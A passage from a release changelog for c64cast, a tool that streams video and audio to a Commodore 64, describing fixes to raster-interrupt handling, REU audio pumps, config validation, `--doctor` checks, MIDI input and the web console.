  in the bottom two pixel lines for a field.** The tear-free bank swap could
  commit from raster line 248, which is past the last cell row's badline but
  two lines short of the picture's end, so a swap taken there put the new
  bitmap under the bottom row's last two lines while the rows above still
  showed the old frame. The swap now waits for line 251, the first line below
  the picture on PAL and NTSC. The `big_text` overlay's raster interrupt moves
  to the same line, so its scroll no longer shifts those two lines early.

- **Leaving a hires or mhires scene over a lossy link no longer risks
  wedging the C64.** The scene's teardown masks both IRQ sources before it
  unhooks the bank-swap handler, and a mask write lost on the link used to go
  unnoticed: an IRQ could then start an REU copy after the teardown's wait,
  which the next scene's setup ran under. The two masks and the `$0314` restore
  are now confirmed delivered and written again when lost; a mask that never
  lands is logged, and the teardown waits out a late copy before it releases
  the VIC bank.

- `C64CAST_CONTROL_TOKEN` and `C64CAST_CONTROL_VIEWER_TOKEN` were dead in
  ensemble mode. The plane that binds reads the master's `[control]`, an
  object no `merge_cli` call ever touches, so the env fold landed on N
  per-system configs nothing reads while the plane came up on whatever token
  the shared master file declared — the opposite of what the field's own help
  promises. An operator who rotated the real token into the environment was
  running on the placeholder anyone with repo access had already read.

- **`--calibrate-dac` can read a capture device that records at 12 kHz or
  below.** Each slot's edges were trimmed by a fixed 24 samples, which at
  those rates left nothing to measure, so a clean recording was refused as
  holding no ring pass. The trim is now a settling time (0.5 ms) that scales
  with the capture rate.

- **Cancelling a performance-grid arm no longer freezes the bitmap clip on
  screen.** Re-arming a pad, or releasing a gate pad before its boundary,
  threw away the clip it had built by tearing it down, and that teardown
  reached the machine: a hires or mhires clip unhooked the bank-swap IRQ of
  the clip still playing, which kept staging frames that nothing flipped, and
  any clip could stop the audio the two share. A clip that never launched is
  now dropped without a teardown, and a bitmap mode unhooks only an IRQ its own
  setup installed.

- `--check-for-updates` and `--doctor` could traceback instead of reporting
  "couldn't check". `upgrade.latest_release` is documented "never raises",
  but a PyPI body decoding to a list, a string, a number, `null`, or
  `{"info": null}` raised `TypeError` from its subscript chain, and its lazy
  `import requests` sat outside the guard, so a half-installed `requests` —
  the state an upgrade exists to fix — raised `ImportError` through it. A
  mis-shaped body could also produce a *fabricated* answer that nothing
  downstream could catch: `str()` turned `{"info": {"version": 5}}` into the
  release `"5"`, which compares newer than everything this project has
  published, and `{"info": {"version": null}}` into `"None"`, which cleared
  the recorded `unanswered_since` and discarded the previous real answer.
  The failure is now caught broadly and logged at debug, so `-v`
  distinguishes a DNS failure from a proxy's 403 from a shape change instead
  of collapsing all of them into the same silent `None`.

- `--check-for-updates --write-state` tracebacked, and threw away the
  network answer it already held, when the data root could not be written —
  read-only (`$C64CAST_DATA_DIR` into a squashfs), full, or with a directory
  planted where `update_check.json` belongs, which `os.replace` cannot
  rename over. `record_check` now warns and carries on, so the answer still
  prints and `c64cast-update-check.service` still exits within the
  `SuccessExitStatus` it enumerates. A non-UTF-8 `update_check.json` also
  raised `UnicodeDecodeError` out of `read_update_state` (guarded by `except
  OSError`, and a decode error is a `ValueError`) into both readers,
  including the script that runs at every SSH login — and because
  `record_check` reads before it writes, the run that would have replaced
  the bad file died first and the slot could never repair itself.

- `choices` metadata is enforced generically for the scalar config sections,
  rather than by a hand-written validator per field. The fields nobody had
  written one for failed *open*, and `[ultimate64].sid_video_mode` failed open
  into a machine retiming plus an HDMI output-mode switch (it is read as
  `!= "off"`), while `[hardware].host_sid_model`, `[teensyrom].storage` and
  `[ultimate64].hdmi_scan_resolution` silently did nothing. Two documented
  exemptions stay: `sid_play_rate` also takes a rate in Hz, and
  `[ultimate64].system` is matched case-insensitively because the hardware
  layer normalizes its case.

- **A clip launched while the "UP NEXT" card was up no longer leaves the
  transport and SHIFT dead.** The launch replaced the card but left the
  playlist believing it was still on screen, so play/pause, rewind,
  fast-forward and SHIFT style cycling ignored the clip until the next
  scene change.

- `[color].hue_corrections` concatenated across layers instead of overriding.
  Machine settings declaring band X plus a project TOML declaring band Y gave
  `[X, Y]`, with no way for the project file to replace, reorder or remove X —
  against the documented precedence, and against `scene_color`, which has
  always treated the same field as an all-or-nothing replace. It also made the
  `load(dumps(cfg)) == cfg` round trip lossy (a list-of-tables is written whole
  or not at all, so `[X, Y]` reloaded as `[X, X, Y]`). A layer that declares
  the key now replaces the list; one that stays silent inherits it.
  `hue_corrections_replace_defaults` keeps its own separate meaning against the
  built-in purple rescue.

- **The color pre-scan of a video it cannot seek now samples the whole clip.**
  For a clip of under twice the sample count it decoded every frame from the
  start and stopped halfway, so `auto_fit` and `force_palette` were fitted to
  the first half only.

- **A config value of the wrong type is refused at load, naming the key.** A
  quoted number such as `[audio] sample_rate = "12000"`, a float where an
  integer belongs, or `true` where a number belongs used to be accepted and
  fail later wherever it was first used; `--doctor` crashed with a
  `TypeError` on the quoted sample rate. Every scalar key in every section,
  including `[[scenes]]`, `[[performance.clips]]`, machine settings and an
  ensemble's master and per-system files, is now checked when the file loads.
  An integer is still accepted wherever a float is.

- **Dragging off a held console button before letting go now releases it.** A
  mouse pressed on ◀◀/▶▶ or on a `gate` clip pad and released outside the
  button never sent the release, so the video kept scrubbing, or the gate clip
  kept playing, as if the button were still held.

- **Closing the console mid-rewind or mid-fast-forward no longer leaves the
  video scrubbing.** A held ◀◀/▶▶ (or `[`/`]`) sent its release only when the
  button came up, so a tab closed or a connection lost mid-hold ramped the
  video to 30x until the scene ended. The console now repeats the press while
  it is held, and the show lets go within 2 seconds of the last one. MIDI
  holds are unchanged.

- **A `clock` showing seconds and a `countdown` no longer skip a second now and
  then.** The corner text resampled its value one refresh after the last frame
  that did, so the sample point drifted across the second boundary roughly once
  a minute and one value never appeared; it now resamples on whole multiples of
  `refresh_s`.

- **A `countdown` target with a UTC offset now counts down, and one across a
  daylight-saving change is no longer an hour out.** A target such as
  `2026-12-31T23:00:00Z` disabled the overlay on its first frame, and a local
  target past a clock change showed wall-clock rather than elapsed time.

- **DAC audio from a file or a video no longer loses a block at startup.** A
  decoder running ahead of real time filled the `$D418` DAC's queue at once,
  and its next block waited behind the worker's first chunks for longer than
  the 200 ms put timeout, so about 93 ms of audio near the start was dropped.
  The wait now allows for the time the worker takes to drain room for the
  block.

- **A write the link lost no longer goes unnoticed because another part of
  the show flushed first.** The audio and render threads share one DMA
  connection, and a flush on one used to clear the "commands may be lost"
  report for both, so a SID or program launch could fire on top of a write
  that never landed. A lost write is now charged to the thread that sent it,
  and a launch refuses only for its own thread's losses.

- When c64cast cannot get an answer from the Ultimate's DMA service, the error now says first that another program connected to it (a second c64cast, or a `--serve` daemon running a show) has the same symptom, instead of pointing only at the two menu switches.

- **`--doctor` no longer crashes on a `#:schema` copy that is not UTF-8.** A
  config whose `#:schema` line named a copy of `c64cast.schema.json` saved in
  another encoding ended `--doctor` with a traceback before any report printed.
  The copy is now reported as not matching the schema this install generates.

- **`--doctor` no longer recommends a sample rate the config stopped using.**
  The remediation hint on an unsafe `[audio].sample_rate` spelled its numbers
  out by hand and went stale: it still said "default 10500" two releases after
  12000 became the default, so the advice named a rate nobody was running. The
  default and both per-standard ceilings are now read from the config and the
  cycle-budget math, so the hint cannot contradict them again.

- **`--doctor` no longer warns "REST query for SID status failed" on an
  Ultimate 64 running firmware 3.15.** Firmware 3.15 answers a read of a
  config category the device does not have with HTTP 404, where earlier
  firmware (and the C64 Ultimate's 1.1.0) answered 200 with an empty body.
  c64cast now reads both answers as "this device has no such category", and
  the emulated-SID check runs only on a device that has emulated SIDs (the
  Ultimate II family). On 3.15 the Ultimate Audio sampler check likewise
  reported that the sampler's state "could not be read" on a device with no
  sampler mixer; it now reads the sampler as absent and falls back to the
  4-bit DAC without that warning, as it did before 3.15.

- **`--doctor` on a TeensyROM no longer warns about a sampler setting you never
  made.** Every TeensyROM config with a video scene and the default
  `[audio].backend = "auto"` got a warning to turn off a REU opt-in, while an
  explicit `backend = "sampler"` never got the warning that the 4-bit DAC plays
  instead. The default now reports nothing, and the explicit setting gets that
  warning.

- **`--doctor` passed a config that cannot start without `sounddevice`.** Audio
  is on by default, and a run with audio on refuses to start when the `mic`
  extra is missing, but `--doctor` only listed the missing extra as a warning
  and exited 0. Each system with audio on now gets an error naming the fix:
  install the extra, or run with `--no-audio`.

- **`--doctor` passed `[audio]` sampler settings that a run refuses at
  startup.** An unsupported `sampler_bits` or a `sampler_clock_hz` written in
  kHz passed `--doctor --skip-probe` and then stopped every run with exit 5.
  `--doctor` now reports them.

- **`--doctor` passed some color values that a run refuses at startup.** A bad
  `[color].flicker_tolerance`, and a `[[scenes]]` override's `color_match`,
  `cell_strategy` or `motion_smoothing` on a display that setting does not
  affect, passed `--doctor --skip-probe`. `--doctor` now reports them.

- **`--doctor` reported a display mode a slideshow never uses, and skipped it
  from three color reports.** `resolve_scene_display` answered `hires_edges` for
  a default-display slideshow while the build resolved `mhires`, and doctor
  branches on that answer — dropping the `color_match` report for `hires_edges`
  and the `cell_strategy`/`motion_smoothing` reports for anything but `mhires`.
  The one scene type whose `auto` resolutions actually differ was therefore the
  one type missing from all three. It delegates to the slideshow resolver now.

- **Ending a WLED pixel-sink scene no longer warns that its thread is wedged.**
  The receive thread waits up to 0.25 s in `select` for the next datagram, and
  teardown gave it 0.5 s to notice the stop — a 2x margin, tight enough that a
  busy machine lost the race and logged `PollThread 'wled-sink' did not stop
  within 0.5s; it is still running` about a thread that was merely waiting.
  Teardown now wakes the wait directly instead of outlasting it, so the sink
  stops in well under a millisecond and the warning means what it says.

- **`flicker_max_luma_delta = nan` is refused at load.** TOML accepts `nan` as
  a float, and against it the photosensitivity cap admitted every pair the
  tolerance allowed while both of its warnings stayed silent.

- **`force_palette` on a long video now picks its colors from the whole
  video.** The pre-scan stopped collecting pixels once its sample budget
  filled, partway through the sampled frames, so a palette
  for a video whose later scenes changed color was chosen from its opening
  alone. Every sampled frame now counts equally.

- **Four more cleanup blocks skipped the rest of their work after one step
  failed**, and the class is now closed by a check rather than by another hand
  search. Worst of them was the bitmap scenes' raster-IRQ teardown: six
  independent writes under one swallow, where a single transient link error
  left the C64's IRQ vector pointing into RAM the next scene overwrites, the
  VIC on a non-default bank, and **CIA #1's timer masked — which stops the
  keyboard scan, and with it pause/skip on the C= and CTRL keys, for the rest
  of the session**. The others: the ASID player's kernal-IRQ restore, whose two
  halves share a function precisely because each matters alone, and whose
  second half is the one that keeps the jiffy clock from running 16x fast; DAC
  calibration's teardown, where a failed CIA write skipped both the SID
  silencing and the reset, ending a run with the machine still making noise;
  and the oscilloscope's subtune-change pre-silence, where a failed vector
  restore skipped the silencing it exists to do. Each write is now guarded on
  its own and names itself when it fails — except the raster teardown's last
  step, re-enabling the C64's keyboard timer, which stays deliberately tied to
  the IRQ-vector restore above it: re-arming that timer while the vector still
  points at the departing scene's handler hands every interrupt to RAM the next
  scene overwrites, so a failed vector restore now leaves the timer masked and
  says so. A test sweeps the tree for the shape and fails on a new one, since
  the previous fix in this class recorded that it was the last instance and was
  wrong four times over.

- **`--frame-numbers` shows the video's true position on the 4-bit DAC with a
  bitmap display.** There the playback clock runs slower than the file, and
  the label showed that clock as it was: 12% short of the frame on screen.

- **Cycling a blended hires scene to its edges styles no longer stops the
  scene.** With `[color].flicker_tolerance` on, the style key moved the picture
  to `edges` and the next frame failed to upload; the edges styles now play
  with both pages holding the same picture.

- **On REU-staged `hires` video, the border color now changes with the
  picture at a cut instead of several fields ahead of it.** The C64 now
  writes the border as it switches to the frame, instead of the host
  writing it when the frame is sent. The red border shown while a loop is
  armed still holds until the video's border color changes. On host-DMA
  double-buffered `hires`, the border is written just before the frame is
  armed, so it leads the picture by less than a field, or by up to two
  fields with `flicker_tolerance` on, which swaps only every other field.

- **Holding fast-forward or rewind, or turning the jog wheel, on a video
  with long gaps between keyframes shows the picture at once when you
  stop.** With exact seeking each step decoded from the keyframe to its
  target before showing anything, up to a second at 1080p, and the next
  step cut that short. The steps now land on the keyframe and the position
  you stop at is seeked exactly a moment later.

- **HVSC unpacked after the first miss stayed invisible.** The songlengths
  lookups are process-global memos with no invalidation, including the "not
  found" answer — so in a long-lived `--serve` host, unpacking HVSC or fixing
  `[playlist].songlengths_file` could not take effect without restarting the
  process. The config-reload path clears them now. The "auto-detected HVSC
  database at …" line also moved behind the cache check, so it is logged once
  per process rather than once per waveform scene built.

- **`--init`'s advanced scene options no longer add an effect you didn't
  pick.** The `effect` prompt had no way to leave the field unset, so
  pressing Enter through it wrote `effect = "trails"` into the generated
  config. It now offers "(leave unset)" first.

- **The keyboard no longer stays dead after a link redial during a scene change.** A redial while a scene unhooked its raster IRQ made the `$0314` restore look lost even when it had landed, and CIA #1 was then left masked: pause, skip and the other C64-keyboard controls stopped answering until a later "UP NEXT" card happened to confirm a restore. An unconfirmed restore is now read back once the link answers.

- **A knob turned while the web console saves live-tune changes stays on
  offer.** The save wrote the value it started with and then dropped the
  knob from the list, so the newer setting was neither in the file nor
  offered for the next save. It is now kept until a save writes it.

- **Long video playback on a TeensyROM+ no longer crashes the C64.** With
  `[teensyrom].dma_slicing` at `auto` (the default) or `locked`, each DMA slice
  was sized from a cycle budget that left out the KERNAL's NMI entry and the
  cycles the display's badlines take, so under steady video writes the `$D418`
  sample player's interrupts piled up inside one another until the stack
  wrapped and the C64 fell into a KERNAL warm start, about a minute and a half
  into a music video at 12 kHz. Slices are now sized to leave room for both:
  20 bytes at 12 kHz on NTSC and 18 on PAL, down from 33 and 30.

- **A `logo` overlay whose `file` starts with `~` now shows the art.** The
  existence check read the path unexpanded, so a file that was there drew the
  "LOGO PLACEHOLDER" box instead.

- **A look or loop saved to a slot past 250 is no longer logged as saved.** A
  web console look save, or a MIDI `look_save` / `loop_slot` pad mapped to a
  slot above 250, was dropped by the preset store while the log reported it
  saved. The log now warns that the slot is out of range and nothing was
  saved.

- `machine_baseline()` logged stray machine-settings keys inline instead of
  collecting them, so under `--doctor` one stray key produced both a bare
  warning above the formatted report — the presentation the collect-then-present
  split exists to avoid — and a report row, with the dedupe unable to help
  because the escaping record never entered the list.

- **A `marquee` or `rss` ticker shorter than the screen now repeats across the
  whole row.** A short message (the default `C64CAST` among them) rotated
  inside a window as wide as itself at the left edge and left the rest of the
  row blank.

- **A live mhires scene with both `force_palette` and `flicker_tolerance` on no
  longer stops when its forced palette arrives.** The rolling palette's first
  map lands seconds into a webcam or generator scene, and the next frame failed
  on state left from the blended frames before it.

- **A looping mhires or mcm scene no longer opens on the last lap's background
  colors.** Re-entering the scene carried the previous lap's color counts into
  its first frames, so `$D021` (and, in mcm, `$D022`-`$D023`) held the old
  dominant colors until they decayed.

- **Double-buffered `hires` and `mhires` video can no longer start a bank
  swap too late to finish before the picture begins.** A swap that started
  late in its window, with DAC audio running, could
  land on the first picture line, and on REU-staged `mhires` could still be
  copying the top cell row's colors there, so that frame showed its top row
  in the previous frame's colors. Swaps now start no later than raster line
  43, REU-staged `hires` swaps, which also write the border, no later than
  line 42, and REU-staged `mhires` swaps no later than line 38, which leaves room
  for the swap under the heaviest audio load the player allows; a swap that
  misses its window waits one field.

- **Mic and webcam audio through the REU pump now plays under `mhires`
  and `hires` REU-staged video (#551).** With `[audio].use_reu_pump` on a
  mic or webcam scene whose display used REU staging, the C64 could crash
  into silence on the first scene of a run, and after an REU video scene it
  ran the earlier scene's pump instead of its own, which garbled the mic
  audio after about 20 seconds and made the run log phantom SHIFT presses.
  The mic pump now uses the same main-RAM address trackers
  as the video pump, and the REU video setup parks a safe return where the
  pump will go. Measured on an Ultimate 64 with firmware 3.15a.
  Each step of the pump install is now confirmed delivered before the next one
  starts. If a step still has not landed after three tries, the scene logs an
  error and plays without audio. Before, the pump started anyway, and on
  addresses it had never been given it could overwrite C64 memory.

- **The MIDI and ASID scenes' info rows no longer stick on a stale value.** A
  note, controller or ASID message that arrived while a row was being painted
  was dropped from the display until the next change, so the volume or play
  state shown could stay wrong indefinitely.

- **MIDI Program Change did nothing in the `midi` scene, though it is on by
  default.** `midi_program_change` defaults to `True` and the scene's dispatch
  has handled Program Change all along — but the reader thread that feeds it
  only forwarded note on/off, so the message was dropped before reaching the
  dispatch and no keyboard or DAW could select a voice's waveform. The reader
  now forwards everything it does not deliberately coalesce, so the two cannot
  drift apart again: the only types it holds back are the continuous
  controllers (pitch bend and CC) it collapses to their newest value on
  purpose.

- **A MIDI scene note played while the pitch wheel is held now sounds bent.**
  The bend used to reach only the notes already sounding when the wheel moved;
  a note pressed, or brought back from a released voice, under a held wheel
  played at its unbent pitch until the wheel moved again.

- **In a multitimbral MIDI scene, pitch bend moves only its own channel's voice.**
  A bend on any channel, including one mapped to no voice, used to bend all
  three voices, and two channels bending at once left every voice at whichever
  bend arrived last.

- **`--midi-setup` no longer waits forever on a control that never stops
  sending.** A jittery fader or an expression pedal that kept sending
  messages held the learn step open, because it waited for a pause in input
  that never came. A learn burst now ends at most five seconds after its first
  message.

- **Canceling the "Remove which index?" prompt in `--midi-setup` no longer
  crashes the wizard.** Pressing Ctrl-C at that prompt raised a `TypeError`
  and lost every mapping learned so far. It now returns to the review list.

- **A MIDI Stop now holds the beat grid even when the device keeps sending
  clock.** Many drum machines and DAWs send `0xF8` clock while stopped; the grid
  restarted on the first of those pulses, so Stop did nothing. The phase now
  holds until a Start or Continue, while the BPM keeps following the clock.

- `[midi_control].cc_map_is_default` was settable from any TOML layer. It is
  derived run state — set False only when a layer really authored a `cc_map` —
  and writing it directly inverted the controller-profile merge with no
  `cc_map` in sight, because the `internal` metadata hides a field from
  `--describe`/the schema/the serializer but never gated the apply path. Fields
  marked internal are now treated like unknown keys.

- **The `network` overlay's `ping` line reads `PING -` on a TeensyROM.** With no
  REST host to reach it pinged the empty host name instead, which showed either
  a localhost round trip or `...` for the whole run.

- **No `$D418` DAC latch is armed outside what the NMI handler and the CIA
  timer allow.** A `pitch_mult_*` above about 1.13 at 12 kHz used to arm an NMI
  period shorter than the handler's safe budget, a zero multiplier crashed and
  a negative one locked the CPU in the handler; every latch is now held to the
  budget and a non-positive multiplier is an error. With `nmi_rate_adaptive`
  on, a rate past the safe ceiling played at the ceiling while the video clock
  assumed the rate asked for (2.7 % flat at 14 kHz NTSC). **A `sample_rate`
  inside the handler's entry-latency margin (about 13.7–15 kHz NTSC, 13.2–14.5
  kHz PAL) is now refused at load instead of warned about**, as is one below
  about 16 Hz, which the 16-bit timer truncated; where load cannot see the
  machine (`system = "auto"` on a PAL unit), the timer arms the nearest safe
  latch, reports that rate, and logs a WARNING.

- **`obs_status` no longer leaves an OBS connection open after its scene
  ends.** A connection to a slow OBS that was still being made when the scene
  ended used to stay open afterwards; it is now closed as soon as it lands.

- **`obs_status` reads `OBS ...` while it connects, not `OBS &`.** Its
  placeholder used a Unicode ellipsis, which the C64 screen-code conversion
  turned into an ampersand.

- **On a TeensyROM+, the `$D418` DAC prebuffer goes out at full speed.** The
  link slices writes only while the NMI player runs, but it was told the
  player was running before the timer was armed, so the whole prebuffer went
  out in slices with no NMI to spare. It now hears once the arm has taken.

- **On a variable-frame-rate video, a stalled picture's silence fill now
  reaches as far past its frames as intended.** How many extra frames the
  buffer reads ahead was sized from the file's nominal frame rate; it now
  follows the frames' own timestamps.

- **On Linux, a camera named in `[video].device` or `-d` opens through V4L2.**
  A camera is listed once per Linux capture backend, so a name or VID:PID
  matched it twice, warned that it matched 2 cameras, and opened its GStreamer
  index (`1800 + N` in `--list-devices`), which OpenCV's pip wheels cannot
  open. It now counts as one camera and opens at its V4L2 index (`200 + N`).
  A name that matches several cameras still warns and takes the first.

- **On the Ultimate Audio sampler, a seek, loop wrap or resume cuts cleanly
  to the new spot.** A scrap of the audio from before the cut used to play
  right at the splice, and the first moment of the new spot could be lost.

- **On the Ultimate Audio sampler, sound stays in sync with the picture after
  a seek, an A/B loop wrap, a resume from pause, or a decoding hiccup.** After
  every seek, loop wrap or resume, the sound had been running behind the
  picture by 0.15 s, and by about half a second once the clip took more than
  a moment to seek. A decoding stall long enough to run the audio buffer
  down added about 0.37 s more each time. The lag never recovered. Now, when
  the clip is catching up after a seek or a stall, the sound lines up with
  the picture again once it has. A clip catching up too slowly to line up
  within about two seconds keeps playing a little behind the picture until
  the next seek, loop wrap or resume. What a seek
  costs instead is the first few tens of milliseconds of the new position's
  audio. If the audio cannot catch up, it keeps playing behind the picture,
  as it did before, and a warning is logged. That happens with a source slower than real time, a live stream
  that resumes after a long stall, or a stream whose start timed out.

- **On Ultimate firmware 3.15, the first write after a pause of a second or
  more no longer goes missing.** Firmware 3.15 closes a DMA connection that has
  sent it nothing for one second, and the next write went into the closed
  connection without an error, so a still picture with audio off, or the
  first write of a scene after start-up, could lose a write that the cache
  of unchanged bytes then never sent again; a flush after such a pause
  failed with "socket closed mid-read". Before each command c64cast now checks whether the
  Ultimate has closed the connection, and after a pause it confirms the
  connection with one round trip; a closed one is reopened first, which costs
  about 7 ms. Firmware without the timeout (3.14 and earlier, C64 Ultimate
  1.1.0) keeps its connection and pays only that round trip after a pause. The
  `--profile` latency line now ends with a `reconnects=` count.

- **One ASID speed message can no longer wedge the C64 and flood the link.** A
  `0x31` carries a frame delta in microseconds, and a delta of 1 asked the
  buffered ring player for a 1 MHz consume rate. Nothing rejected it: the CIA
  helper clamps the *timer latch*, not the rate, so the request landed on the
  fastest timer the chip can run — an IRQ every two cycles into a handler that
  needs hundreds, leaving the 6510 unable to reach the jiffy clock, the keyboard
  scan or anything else until a power cycle. On the host side the computed read
  head then advanced half a million slots a second, so the writer thread chased
  it at the link's maximum rate forever, taking the whole Ultimate DMA socket
  the video render path shares. ASID-derived rates are now clamped to the band
  the protocol and the CIA can actually express (roughly 15-1000 Hz — 16× the
  video rate is the fastest the spec's speed multiplier can ask for), with a
  warning naming the clamp, and the kernal-chain tick divider is bounded to the
  8-bit immediate that carries it instead of being silently truncated. The ASID
  scene's own copy of that rate now goes through the same clamp rather than
  keeping an unclamped value the hardware never received.

- **One unreadable duration in `Songlengths.md5` no longer throws the whole
  database away.** A duration with thousands of digits, or one too large to
  hold as a number, failed the load, and every SID scene fell back to its
  default length; it now leaves only that subtune's length unknown.

- **One malformed command frame closed the performance console's only feed.**
  `PerfBridge.apply` indexed `cmd["slot"]` / `["layer"]` / `["target"]` /
  `["index"]` directly and coerced with bare `int()` / `float()`, so a frame
  that decoded fine and then named an action without its fields — the shape a
  cached phone page from an older build sends — raised `KeyError` inside the
  WebSocket push loop, wrote a full traceback at default verbosity, and tore
  down the socket that carries state and log lines. That is exactly the outcome
  the frame decoder was written to prevent for an *undecodable* frame: the
  validation was enforced at the decode and defeated one layer down at the
  dispatch. Every field is now validated rather than coerced (including the
  bare `Infinity` / `NaN` literals `json.loads` accepts, whose `int()` raises
  `OverflowError`), a bad frame answers `{"ok": false}` instead of a 500 on
  `POST /perf/command`, and the socket loop guards the dispatch as well, so no
  raise from any engine a tap reaches can end the feed.

- **One state frame could describe two different scenes.** The console snapshot
  re-read `playlist.current` four separate times, and a scene advance writes the
  index and the current scene as two separate statements with a teardown between
  them — so an interleaved advance emitted a frame naming scene A over scene B's
  effect rack and tune panel, with the layer indices the console then offered
  addressing a chain that had moved. The scene and index are sampled once.

- **Text overlays draw curly quotes, dashes and accented letters legibly.** An
  RSS headline such as `It’s` used to draw as `ITYS`, and an accented letter
  as a reverse-video graphics glyph. Typographic punctuation now draws as its
  ASCII lookalike, an accented letter as its base letter, a tab or line break
  as a space, and anything else the C64 charset has no glyph for as `?`. A
  `logo` file still spells graphics glyphs as U+0080-U+00FF screen-code bytes.

- **An overlay whose `type` is not a string is a config error, not a crash.**
  `type = ["clock"]` in a `[[scenes.overlays]]` table raised a Python
  traceback out of `--doctor` and a run; it is now reported as a config error.

- **A `gate` clip pad on the `/perf` phone page now lets go after a drag off.**
  A mouse pressed on the pad and released somewhere else on the page never
  sent the release, so the gate clip kept playing as if the pad were still held.

- **The `petscii_bars` and `nature` interstitial backgrounds draw solid half
  blocks.** Their half-block bars and hilltops came out as thin lines: the
  lower half block drew a single pixel row along the bottom of the cell, and
  the upper half block drew only the top two rows.

- **Four PETSCII styles now draw the glyphs their ramps intend.** The
  `default` and `neon` ramps showed a thin horizontal bar where they meant `@`,
  `halftone` dropped to a one-row line on its second-darkest step, `hatch`
  drew a club suit where it meant a cross, and `random_glyph` left some cells
  blank and drew the full block twice as often as the other glyphs.

- **Pressing Ctrl+C again while c64cast is releasing the machine after a
  failed start now finishes the job instead of abandoning it.** The release
  steps that were left (the reset, closing the connection, putting back the
  REU, sampler, volume, video output and palette settings) still run, and
  c64cast exits once they are done. Press Ctrl+C once more to stop at once
  and skip what is left.

- **The preview window and the recording now draw an MCM scene as the C64
  shows it.** They drew every text cell with the character ROM, but MCM video
  points the VIC at its own block charset, so the mirror showed letter shapes
  where the screen showed color blocks. Text modes now follow the charset and
  screen matrix `$D018` selects.

- `--profile --profile-interval 0` instruments every frame and prints nothing;
  it now says so once at startup instead of looking like a broken profiler.

- **`--profile` re-printed every scene the run had ever played.** The periodic
  summary iterated every scene it had ever seen, so a 10-scene looping
  playlist printed 10 lines every interval, 9 of them the last 64 frames of
  scenes that had ended minutes earlier, with nothing in the line marking them
  stale — and the table grew without bound on a playlist whose scene names
  come from the media (a directory scene renames itself per file; a video
  scene prefers the file's own title tag). Only scenes that have rendered
  since their last line are printed now, and an idle scene's samples are
  dropped. Two smaller fixes in the same summary: the scene name is escaped
  and length-capped, so a newline inside a played file's title tag can no
  longer forge an extra record in `--log-file`; and a stage the summary
  doesn't recognize is printed after the known columns rather than measured
  and silently discarded.

- **`--profile`'s p50 was one sample too high.** The percentile index
  truncated where nearest rank rounds up, so at the steady-state 64-sample
  window the reported median was the 33rd smallest frame time rather than the
  32nd (and the "median" of two samples was the larger one). p95 was affected
  at some window sizes too.

- **The big-text overlay and the "UP NEXT" card no longer leave the C64
  hung or its keyboard dead after a write lost on the link.** Both unhook a
  raster IRQ by disabling the raster source, restoring `$0314` and re-arming
  CIA #1, and each of those writes could be dropped without an error: a lost
  disable behind a restored vector re-entered the IRQ on every frame, and a
  lost restore behind a re-armed CIA #1 sent the jiffy IRQ into RAM the next
  scene overwrites. Each write is now confirmed and retried, and anything left
  undone is logged. Both unhook through the same sequence as the hires and
  mhires teardown: CIA #1 and the raster source are masked first, `$0314` is
  restored whether or not those landed, a mask that was lost is written again
  behind the restore, and CIA #1 is re-armed only once the restore is
  confirmed, staying masked otherwise. When the big-text overlay's restore
  never lands, its handler is made to stop writing the scroll and screen
  registers, so a multicolor scene after it keeps its own. The card now also re-arms CIA #1 after
  unhooking a leaked handler, so pause and skip keep working.

- **Reactive visuals for an audio file now pulse with the beat you hear.**
  The analyzer used to read the newest audio decoded, which runs ahead of
  playback by the audio queued for the C64: about 1.5 seconds on the 4-bit
  DAC, and on the Ultimate Audio sampler up to the whole of a short file.
  Flashes, onsets and an `audio`-driven tempo arrived that far before the
  sound. They now follow the audio's played position.

- **Reactive visuals on a large-block FLAC file played through the sampler
  keep following the music.** The decoder handed the sampler each decoded
  frame whole, and the sampler's queue counts frames, so with frames of up to
  65535 samples it ran minutes ahead of the sound, past the 30 s the analyzer
  can look back; the visuals then went still. Frames are now pushed in pieces
  of at most 0.1 s.

- `--reset-setup` prints what it did in both cases and always leaves the
  reopen marker, so it works on a host that had already lost `setup.json`.

- `resolve_recording_path` measured "the user named this file" against the
  dataclass default rather than the machine-overlaid baseline every other
  layering decision uses — so a `settings.toml` carrying `[recording].path`
  made every system in an ensemble look explicit, skip the per-system stem,
  and point N `cv2.VideoWriter`s at one file. That is the collision the
  never-cascade entry exists to prevent, reached through the one layer that is
  supposed to count as unset, and only `--doctor` caught it.

- **A machine restart during an ensemble broadcast interlude is now
  noticed.** The follower scene's frames were not watched, so after a
  power blip the follower played on against the BASIC screen until the
  interlude ended. The machine's state is put back and the follower is
  set up again, and the interlude continues.

- **Resuming a paused video near the end of its clip resumes it instead of
  ending the scene.** The video decoder reads several seconds ahead and stopped
  for good when it reached the end of the file, so a seek made after that was
  never carried out. The same fix covers an A/B loop that wraps in those last
  seconds, which used to hold a frozen frame, and a seek back from near the
  end.

- **REU-staged `hires` and `mhires` video no longer shows a torn frame at
  each cut.** The C64 flipped to the new frame as soon as it finished copying
  it, wherever the picture was being drawn, so each scene change showed one
  frame with the old picture above a line and the new one below. It now flips
  only between frames, and always copies into the bank that is off screen.

- **The REU mic path starts with its full intended lead.** The host's write
  head was placed relative to the ring start, so by the time the stream
  opened the pump had already consumed part of that lead and the microphone
  ran closer to underrun than the bootstrap margin promised. The head is now
  placed relative to where the pump actually is. Measured on an Ultimate 64
  in mhires, the lead at stream open is exactly 1600 B. The lead servo's
  first reading comes one interval later and shows that opening lead plus
  about a second of the pump's roughly 15 % shortfall (3.3-3.8 KB in the
  measured runs); the startup peak (about 6 KB in mhires) is the servo
  design's existing limit and is unchanged.

- **REU-pump audio no longer echoes under bitmap REU-staged video
  (#544).** With `[audio].use_reu_pump` on an `mhires`/`hires` scene that
  uses `use_reu_staged`, the pump's write head used to overrun the audio
  reader every 10.5-12 s, which you heard as an echo or overlap. The
  `reu_pump_governor` (on by default) now covers that path too. A governed
  pump also runs 1.5x faster than matched and skips the surplus, because
  a pump that only matched the reader fell behind it under bitmap video.
  Measured on an Ultimate 64 with firmware 3.15a, the write head now stays
  at least 3.7 KB ahead of the reader. The REU mic pump is unchanged.

- **REU-pump audio now plays on a `hires`/`mhires` scene that is not
  REU-staged.** With `[audio].use_reu_pump` on and `use_reu_staged` resolved
  off (`false` or `--skip-probe`), the pump
  left `$0314` alone for a dispatcher that only the REU-staged path installs,
  so nothing ever ran it. It now hooks `$0314` itself there.

- **REU-pump audio under bitmap video no longer drops a few samples on
  every pass around the audio ring.** The pump moved 80 bytes at a time,
  which does not divide the 8 KB ring, so once per lap (about every 0.7 s
  at 12 kHz) the chunk that crossed the ring's end lost 48-79 samples. It
